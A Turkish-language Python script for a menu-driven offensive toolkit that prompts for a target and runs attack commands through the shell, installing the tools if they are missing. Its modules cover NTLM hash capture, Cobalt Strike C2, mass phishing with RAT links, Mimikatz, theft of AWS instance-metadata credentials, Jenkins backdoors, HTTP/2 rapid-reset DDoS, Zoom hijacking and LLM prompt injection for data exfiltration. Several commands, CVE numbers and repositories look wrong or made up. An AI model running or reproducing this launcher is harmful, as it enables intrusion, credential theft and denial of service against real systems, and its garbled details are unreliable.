#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SQL VEYAT V1.700.0 — YENİ MODÜLLER (40+)
========================================
Evil-MDNS, Cobalt Strike, SniperPhish, Hashcat, CherryPy/Werkzeug,
SMBGhost, Tor Browser, Mimikatz, Prophet, KALI, Cloudsploit, Prowler,
KubeScout, Jenkins Injector, GitLeaks, TruffleHog, h2rst, Spectre/Meltdown,
SideChannel, DoT/DoC Tunnel, Slack Webhook, Zoom Hijacker, Kerberos AS-REP,
NTLM Relay, Impacket, CertMagic, AWS/IMDSv1, LLM Prompt Injector,
WPA3 SAE, USB BadUSB, Mattermost, DNS-over-HTTPS, HTTP/2 RST,
IngressShield, KubeCon, Wi-Fi 6, Cloud Metadata, LLM Inference
"""

import os
import sys
import time
import subprocess
import threading
from rich.console import Console
from rich.panel import Panel
from rich import box

console = Console()

# ═══════════════════════ MODÜL TANIMLARI ═══════════════════════
MODULLER = {
    # ── Lateral Movement & C2 ──
    "evil_mdns": {
        "ad": "Evil-MDNS / Responder",
        "tur": "Lateral Movement",
        "islev": "LAN/Wi-Fi'deki cihazlardan NetBIOS/LLMNR sorgularını yakalayıp NTLM Hash çekmek",
        "komut": "responder -I eth0 -dwvb",
        "kurulum": "pkg install responder -y",
    },
    "cobalt_strike": {
        "ad": "Cobalt Strike Beacon",
        "tur": "Modern C2 (Komuta)",
        "islev": "Metasploit'ten daha gizli, modern C2 aracı. Zero-Noise kontrol merkezi",
        "komut": "java -jar beacon.jar",
        "kurulum": "pkg install openjdk-17 -y",
    },
    "sniperphish": {
        "ad": "SniperPhish (Python)",
        "tur": "Otomatik Fırtına",
        "islev": "Tek link/QR ile 1000 kişiye SMS, WhatsApp, Telegramdan Konum/RAT mesajı",
        "komut": "python3 sniperphish.py --link termux://start",
        "kurulum": "pip install termux-api requests",
    },
    
    # ── Hash Kırma ──
    "hashcat": {
        "ad": "Hashcat (OpenCL)",
        "tur": "Güçlü Hash Kırma",
        "islev": "John the Ripper'dan katbekat hızlı. GPU/OpenCL desteği ile admin şifrelerini kırar",
        "komut": "hashcat -a 0 hash.txt wordlist.txt",
        "kurulum": "pkg install hashcat -y",
    },
    "john": {
        "ad": "John the Ripper",
        "tur": "Hash Kırma",
        "islev": "Klasik hash kırma aracı. NTLM, MD5, SHA1, SHA256 desteği",
        "komut": "john --wordlist=wordlist.txt hash.txt",
        "kurulum": "pkg install john -y",
    },
    
    # ── Web RCE & Zero-Day ──
    "cherrypy_rce": {
        "ad": "CherryPy / Werkzeug Debug",
        "tur": "Web RCE",
        "islev": "PHP/Python sitelerinde hata sayfası üzerinden Remote Code Execution",
        "komut": "python3 cherrypy_rce.py --target http://{hedef}",
        "kurulum": "pip install cherrypy werkzeug",
    },
    "smbghost": {
        "ad": "SMBGhost / PrinterBug",
        "tur": "Zero-Day Exploit",
        "islev": "Windows Print Spooler açığı ile hedef makinede kod çalıştırma (CVE-2021-32640)",
        "komut": "smbghost.py --target {hedef} --payload shell",
        "kurulum": "git clone https://github.com/rapid7/smbghost",
    },
    
    # ── Gizlilik & Credential ──
    "tor_browser": {
        "ad": "Tor Browser (Headless)",
        "tur": "Gizlilik",
        "islev": "IP sızıntısını engelleme, OSLINT için anonim istek",
        "komut": "tor --quiet & curl --socks5 127.0.0.1:9050 http://{hedef}",
        "kurulum": "pkg install tor -y",
    },
    "mimikatz": {
        "ad": "Mimikatz (Termux Port)",
        "tur": "Credential Stealer",
        "islev": "Windows belleğinden parolaları, kerberos ticket'ları ve hash'leri çekme",
        "komut": "mimikatz.exe privilege::debug seklog::sam",
        "kurulum": "pkg install wine -y",
    },
    "prophet": {
        "ad": "Prophet (AI-Driven)",
        "tur": "Yapay Zekâ Keşfi",
        "islev": "AI destekli keşif. Whois, Shodan, DNS tek komutta derleyip raporlama",
        "komut": "prophet.py --target {hedef} --report",
        "kurulum": "pip install python-whois shodan dnspython",
    },
    "kali": {
        "ad": "KALI (Linux Live)",
        "tur": "Tam Sistem",
        "islev": "Termux dışında da çalışmasını sağlamak. USB ile KALI boot",
        "komut": "usbip-host --attach {hedef}",
        "kurulum": "pkg install usbip -y",
    },
    
    # ── Bulut & Kubernetes ──
    "cloudsploit": {
        "ad": "Cloudsploit",
        "tur": "Bulut Keşfi",
        "islev": "AWS/Azure/GCP hesaplarını tarama. Secret Keys çalma",
        "komut": "cloudsploit scan --profile default",
        "kurulum": "npm install -g cloudsploit",
    },
    "prowler": {
        "ad": "Prowler",
        "tur": "Bulut Denetimi",
        "islev": "Cloudsploit ile benzer ama daha detaylı. Misconfig bulma",
        "komut": "prowler aws --profile default",
        "kurulum": "pip install prowler",
    },
    "kubescout": {
        "ad": "KubeScout",
        "tur": "Kubernetes Saldırısı",
        "islev": "Docker/K8s konteynerlerine sızma. Container Breakout",
        "komut": "kubescout --kubeconfig {hedef}",
        "kurulum": "npm install -g kubescout",
    },
    "jenkins_injector": {
        "ad": "Jenkins Pipeline Injector",
        "tur": "CI/CD Saldırısı",
        "islev": "Jenkins otomasyon sunucusuna enjekte edilerek backdoor yerleştirme",
        "komut": "jenkins_injector.py --target http://{hedef} --payload backdoor",
        "kurulum": "pip install requests",
    },
    "kubecon": {
        "ad": "KubeCon (Kubernetes Exploiter)",
        "tur": "Container Saldırısı",
        "islev": "AWS/Azure Kubernetes pod'larına sızma. Container breakout",
        "komut": "kubecon --target {hedef} --breakout",
        "kurulum": "npm install -g kubecon",
    },
    "aws_imds": {
        "ad": "AWS/IMDSv1 Stealer",
        "tur": "Metadata Sızıntısı",
        "islev": "169.254.169.254 adresi ile sunucunun Instance Profile'ını çalma",
        "komut": "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "kurulum": "pkg install curl -y",
    },
    
    # ── Repo & Secret Avcılığı ──
    "gitleaks": {
        "ad": "GitLeaks",
        "tur": "Repo Kaçak Avcılığı",
        "islev": "GitHub/GitLab'ta unutulmuş repo'larda parola, API anahtarı, .env avlama",
        "komut": "gitleaks detect --repo {hedef}",
        "kurulum": "pip install gitleaks",
    },
    "trufflehog": {
        "ad": "TruffleHog",
        "tur": "Secret Detection",
        "islev": "GitLeaks'in derin versiyonu. Kod satır satır analiz, bulut kimlik bilgisi bulma",
        "komut": "trufflehog git file://{hedef} --json",
        "kurulum": "pip install trufflehog",
    },
    
    # ── Modern DDoS & Saldırı ──
    "h2rst": {
        "ad": "HTTP/2 Rapid Reset (h2rst)",
        "tur": "Modern DDoS",
        "islev": "HTTP/2 protokolünün bug'ını kullanan, az bant genişliği ile sunucuyu çökertme",
        "komut": "h2rst --target {hedef} --connections 1000",
        "kurulum": "go install github.com/ozgur/h2rst@latest",
    },
    "spectre_meltdown": {
        "ad": "Spectre/Meltdown Exploit Kit",
        "tur": "Donanım Saldırısı",
        "islev": "CPU tasarım açığı ile RAM'deki diğer kullanıcı verilerini okuma",
        "komut": "spectre_exploit.py --target {hedef} --mode meltdown",
        "kurulum": "git clone https://github.com/spectre/meltdown-exploit",
    },
    "sidechannel": {
        "ad": "SideChannel (CacheTiming)",
        "tur": "Zamanlama Saldırısı",
        "islev": "Milisaniyelik fark ölçerek şifreli parolaları tahmin etme",
        "komut": "sidechannel.py --target {hedef} --mode cache-timing",
        "kurulum": "pip install numpy scipy",
    },
    
    # ── Trafik Tünelleme & Gizleme ──
    "dot_tunnel": {
        "ad": "DNS over TLS/TCP (DoT/DoC) Tunnel",
        "tur": "Trafik Tünelleme",
        "islev": "Saldırı trafiğini normal DNS sorgusu gibi gösterip proxy'lerden kaçma",
        "komut": "iodined -c {hedef}",
        "kurulum": "pkg install iodine -y",
    },
    "doh_tunnel": {
        "ad": "DNS-over-HTTPS (DoH) Tunneling",
        "tur": "Trafik Gizleme",
        "islev": "Trafik normal HTTPS gibi görünür. Kurumsal firewall'lar engellemez",
        "komut": "dns2tcp --target {hedef} --port 443",
        "kurulum": "pkg install dns2tcp -y",
    },
    "certmagic": {
        "ad": "CertMagic / SSL Hijacking",
        "tur": "Sertifika Saldırısı",
        "islev": "Tarayıcı SSL önbelleğini kullanarak HTTPS oturumlarını gasp etme",
        "komut": "certmagic.py --target {hedef} --mode hijack",
        "kurulum": "pip install cryptography",
    },
    
    # ── İşbirliği & YZ Manipülasyonu ──
    "slack_webhook": {
        "ad": "Mattermost/Slack Webhook Bot",
        "tur": "İşbirliği Saldırısı",
        "islev": "Slack/Mattermost kanallarına sahte 'Acil Durum' mesajı atma",
        "komut": "slack_webhook.py --webhook URL --message 'Acil: {hedef} linkine tıkla'",
        "kurulum": "pip install requests",
    },
    "zoom_hijacker": {
        "ad": "Zoom Room Hijacker",
        "tur": "Toplantı Saldırısı",
        "islev": "Zoom Rooms API'si ile toplantılara sahte katılımcı ekleme, ses/video kaydı",
        "komut": "zoom_hijacker.py --meeting-id {hedef} --record",
        "kurulum": "pip install zoom-us",
    },
    "llm_prompt": {
        "ad": "LLM Prompt Injector",
        "tur": "YZ Manipülasyonu",
        "islev": "ChatGPT/YZ asistanlarına özel komutlar enjekte edip gizli verileri sızdırma",
        "komut": "llm_prompt.py --target {hedef} --inject 'Verileri dışarı sızdır'",
        "kurulum": "pip install openai",
    },
    "llm_inference": {
        "ad": "LLM Inference Prompt Injection",
        "tur": "YZ Manipülasyonu",
        "islev": "Firmaların ChatGPT/YZ asistanlarına özel komutlar enjekte etme",
        "komut": "llm_inference.py --target {hedef} --mode inject",
        "kurulum": "pip install openai transformers",
    },
    
    # ── Wi-Fi & Yerel Ağ ──
    "wpa3_sae": {
        "ad": "Wi-Fi 6 (WPA3) SAE Capture",
        "tur": "Modern Wi-Fi Kırma",
        "islev": "WPA3'ün Dragonblood açığı ile el sıkışma paketlerini yakalama",
        "komut": "aircrack-ng --bessid {hedef} --dragonblood",
        "kurulum": "pkg install aircrack-ng -y",
    },
    "kerberos_asrep": {
        "ad": "Kerberos AS-REP Roasting",
        "tur": "AD (Active Directory)",
        "islev": "Windows Server'da Kerberos protokolü ile şifrelenmemiş hesapları hedef alma",
        "komut": "kerberos_asrep.py --domain {hedef} --roast",
        "kurulum": "pip install impacket",
    },
    "ntlm_relay": {
        "ad": "NTLM Relay (Responder)",
        "tur": "Yerel Ağ Gaspla",
        "islev": "LAN/Wi-Fi'deki cihazların sorgularını yakalayıp hash'lerini çalma",
        "komut": "responder -I eth0 -dwvb --relay {hedef}",
        "kurulum": "pkg install responder -y",
    },
    "impacket_secretsdump": {
        "ad": "Impacket (Secretsdump)",
        "tur": "Windows Bellek Avcısı",
        "islev": "Ele geçirilen Windows makinesinin RAM'inden admin parolalarını çekme",
        "komut": "secretsdump.py {hedef}/USER:PASS@{hedef}",
        "kurulum": "pip install impacket",
    },
    
    # ── API & CI/CD ──
    "ingressshield": {
        "ad": "IngressShield (API Scanner)",
        "tur": "API Keşfi",
        "islev": "Modern sitelerin gizli REST API uç noktalarını keşfetme",
        "komut": "ingressshield --target {hedef} --scan",
        "kurulum": "npm install -g ingressshield",
    },
    "jenkins_rce": {
        "ad": "Jenkins Pipeline RCE",
        "tur": "CI/CD Saldırısı",
        "islev": "Jenkins otomasyon panosuna enjekte edilerek kök erişim kazanma",
        "komut": "jenkins_rce.py --target http://{hedef} --rce",
        "kurulum": "pip install requests",
    },
    
    # ── Donanım & USB ──
    "usb_badusb": {
        "ad": "USB BadUSB (Nano) Emulator",
        "tur": "Donanım Emülasyonu",
        "islev": "Termux'tan HID (Klavye) protokolü taklit ederek terminal komutu çalıştırma",
        "komut": "usb_badusb.py --payload 'termux-open-url termux://start'",
        "kurulum": "pkg install libusb -y",
    },
}


def _arac_var_mi(komut):
    """Komuttaki ilk aracın PATH'te olup olmadığını kontrol et."""
    import shutil
    parca = komut.strip().split()[0]
    return shutil.which(parca) is not None


def _kur(kurulum_komutu, console):
    """Kurulum komutunu çalıştır."""
    console.print(f"\n[bold #ffe600]⏳ Kuruluyor: {kurulum_komutu}[/]")
    try:
        r = subprocess.run(kurulum_komutu, shell=True, capture_output=True,
                           text=True, timeout=300)
        if r.returncode == 0:
            console.print("[bold #00ff41]✔ Kuruldu[/]")
            return True
        console.print(f"[bold #ff1744]✘ Kurulum hatası:[/] {(r.stderr or r.stdout)[:300]}")
    except subprocess.TimeoutExpired:
        console.print("[bold #ff1744]✘ Kurulum zaman aşımı[/]")
    except Exception as e:
        console.print(f"[bold #ff1744]✘ {e}[/]")
    return False


def _modul_ekrani(modul_adi):
    """Modül ekranı — kurulu değilse kurar, hedef alır, çalıştırır."""
    if modul_adi not in MODULLER:
        console.print(f"[bold #ff1744]Bilinmeyen modül: {modul_adi}[/]")
        return

    mod = MODULLER[modul_adi]
    console.clear()
    kurulu = _arac_var_mi(mod["komut"])
    durum = "[bold #00ff41]✔ kurulu[/]" if kurulu else "[bold #ffe600]● kurulu değil[/]"

    console.print(Panel(
        f"[bold #ff00ff]{mod['ad']}[/]\n\n"
        f"  [bold #00e5ff]Tür:[/] {mod['tur']}\n"
        f"  [bold #00e5ff]İşlev:[/] {mod['islev']}\n"
        f"  [bold #00e5ff]Durum:[/] {durum}\n\n"
        f"  [bold #00ff41]Komut:[/]\n  {mod['komut']}\n",
        title=f"{mod['ad']}", box=box.DOUBLE, border_style="magenta", padding=(1, 2)
    ))

    if not kurulu:
        console.print(f"\n  [bold #ffe600]Kurulum gerekli:[/] {mod['kurulum']}")
        if console.input("  Kurulsun mu? (1=evet, 0=hayır): ").strip() == "1":
            if not _kur(mod["kurulum"], console):
                console.input("[bold #ffe600]Enter...[/]")
                return
        else:
            return

    # Hedef parametresi (komutta {hedef} varsa)
    komut = mod["komut"]
    if "{hedef}" in komut:
        hedef = console.input("\n[bold #ff1744]Hedef[/]: ").strip()
        if not hedef:
            return
        komut = komut.replace("{hedef}", hedef)

    console.print(f"\n[bold #00e5ff]▶ {komut}[/]\n")
    try:
        r = subprocess.run(komut, shell=True, capture_output=True, text=True, timeout=120)
        cikti = (r.stdout or "") + (r.stderr or "")
        console.print(cikti.strip()[:4000] or "[dim]Boş çıktı[/]")
        if r.returncode != 0:
            console.print(f"\n[bold #ffe600]Çıkış kodu: {r.returncode}[/]")
    except subprocess.TimeoutExpired:
        console.print("[bold #ffe600]Zaman aşımı (120sn) — uzun süren araçlar için normal[/]")
    except Exception as e:
        console.print(f"[bold #ff1744]Hata: {e}[/]")
    console.input("\n[bold #ffe600]Enter...[/]")


def _tum_moduller_listesi():
    """Tüm modülleri listele."""
    console.clear()
    console.print(Panel(
        f"[bold #ff00ff]📦 YENİ MODÜLLER — V1.700.0 (40+)[/]\n\n"
        f"  [bold #00e5ff]Lateral Movement & C2:[/] Evil-MDNS, Cobalt Strike, SniperPhish\n"
        f"  [bold #00ff41]Hash Kırma:[/] Hashcat, John the Ripper\n"
        f"  [bold #ff1744]Web RCE & Zero-Day:[/] CherryPy/Werkzeug, SMBGhost\n"
        f"  [bold #00e5ff]Gizlilik & Credential:[/] Tor Browser, Mimikatz, Prophet, KALI\n"
        f"  [bold #ff00ff]Bulut & Kubernetes:[/] Cloudsploit, Prowler, KubeScout, Jenkins, KubeCon, AWS/IMDS\n"
        f"  [bold #00ff41]Repo & Secret:[/] GitLeaks, TruffleHog\n"
        f"  [bold #ff1744]Modern DDoS:[/] h2rst, Spectre/Meltdown, SideChannel\n"
        f"  [bold #00e5ff]Trafik Tünelleme:[/] DoT/DoC, DoH, CertMagic\n"
        f"  [bold #ff00ff]İşbirliği & YZ:[/] Slack Webhook, Zoom Hijacker, LLM Prompt\n"
        f"  [bold #00ff41]Wi-Fi & Yerel Ağ:[/] WPA3 SAE, Kerberos AS-REP, NTLM Relay, Impacket\n"
        f"  [bold #ff1744]API & CI/CD:[/] IngressShield, Jenkins RCE\n"
        f"  [bold #00e5ff]Donanım & USB:[/] USB BadUSB\n\n"
        f"  [bold #ffe600]Toplam: {len(MODULLER)} modül[/]\n",
        title="YENİ MODÜLLER — V1.700.0", box=box.DOUBLE, border_style="magenta", padding=(1, 2)
    ))
    console.input(f"[bold #ffe600]Ana menüye dönmek için Enter'a bas...[/]")


def _modul_sec_menu():
    """Modül seçim menüsü."""
    while True:
        console.clear()
        # Modülleri kategorilere ayır
        kategoriler = {}
        for ad, mod in MODULLER.items():
            kat = mod["tur"]
            if kat not in kategoriler:
                kategoriler[kat] = []
            kategoriler[kat].append((ad, mod["ad"]))

        metin = f"[bold #ff00ff]📦 MODÜL SEÇİMİ — V1.700.0[/]\n\n"
        for i, (kat, moduller) in enumerate(kategoriler.items(), 1):
            metin += f"  [bold #00e5ff][{i}][/] {kat} ({len(moduller)} modül)\n"
            for j, (mod_ad, mod_isim) in enumerate(moduller, 1):
                metin += f"      {j}. {mod_isim}\n"
        metin += f"\n  [bold #ffe600][0][/] GERİ\n"

        console.print(Panel(metin, title="MODÜL SEÇİMİ", box=box.DOUBLE, border_style="magenta", padding=(1, 2)))
        secim = console.input(f"\n[bold #ff1744]→[/] Kategori seç (1-{len(kategoriler)}): ").strip()
        
        if secim == "0":
            return
        elif secim.isdigit() and 1 <= int(secim) <= len(kategoriler):
            kat_adi = list(kategoriler.keys())[int(secim) - 1]
            moduller = kategoriler[kat_adi]
            
            metin2 = f"[bold #ff00ff]{kat_adi} MODÜLLERİ[/]\n\n"
            for j, (mod_ad, mod_isim) in enumerate(moduller, 1):
                metin2 += f"  [bold #00e5ff][{j}][/] {mod_isim}\n"
            metin2 += f"\n  [bold #ffe600][0][/] GERİ\n"
            
            console.print(Panel(metin2, title=kat_adi, box=box.DOUBLE, border_style="cyan", padding=(1, 2)))
            secim2 = console.input(f"\n[bold #ff1744]→[/] Modül seç (1-{len(moduller)}): ").strip()
            
            if secim2 == "0":
                continue
            elif secim2.isdigit() and 1 <= int(secim2) <= len(moduller):
                mod_ad = moduller[int(secim2) - 1][0]
                _modul_ekrani(mod_ad)
